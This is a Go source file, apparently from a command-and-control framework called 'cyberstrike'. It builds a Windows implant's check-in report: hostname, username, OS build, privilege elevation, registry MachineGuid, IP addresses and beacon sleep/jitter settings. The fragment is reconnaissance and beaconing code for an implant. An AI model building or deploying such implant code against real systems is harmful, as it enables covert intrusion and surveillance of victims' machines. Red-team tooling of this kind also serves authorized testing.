//go:build windows

package main

import (
	"fmt"
	"os"
	"os/user"
	"runtime"
	"strings"
	"time"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
	"google.golang.org/protobuf/types/known/timestamppb"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/provision"
)

func collectCheckin(cfg provision.ImplantConfig) *pb.CheckinReport {
	hostname, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil {
		username = u.Username
	}
	osBuild := runtime.GOOS
	if v := windows.RtlGetVersion(); v != nil {
		osBuild = fmt.Sprintf("%d.%d.%d", v.MajorVersion, v.MinorVersion, v.BuildNumber)
	}
	integrity := "medium"
	if windows.GetCurrentProcessToken().IsElevated() {
		integrity = "high"
	}
	return &pb.CheckinReport{
		ImplantUuid: cfg.ImplantUUID, Hostname: hostname, OsFamily: "windows", OsBuild: osBuild,
		Arch: runtime.GOARCH, Username: username, Uid: 0, MachineId: windowsMachineID(),
		AgentVersion: mutatedAgentVersion(), SleepSec: cfg.SleepSec, JitterPct: cfg.JitterPct,
		IpAddresses: ipv4Addresses(), Integrity: integrity, StartedAt: timestamppb.New(time.Now().UTC()),
	}
}

func windowsMachineID() string {
	k, err := registry.OpenKey(registry.LOCAL_MACHINE, `SOFTWARE\Microsoft\Cryptography`,
		registry.QUERY_VALUE|registry.WOW64_64KEY)
	if err == nil {
		defer k.Close()
		if value, _, err := k.GetStringValue("MachineGuid"); err == nil {
			return strings.TrimSpace(value)
		}
	}
	return ""
}
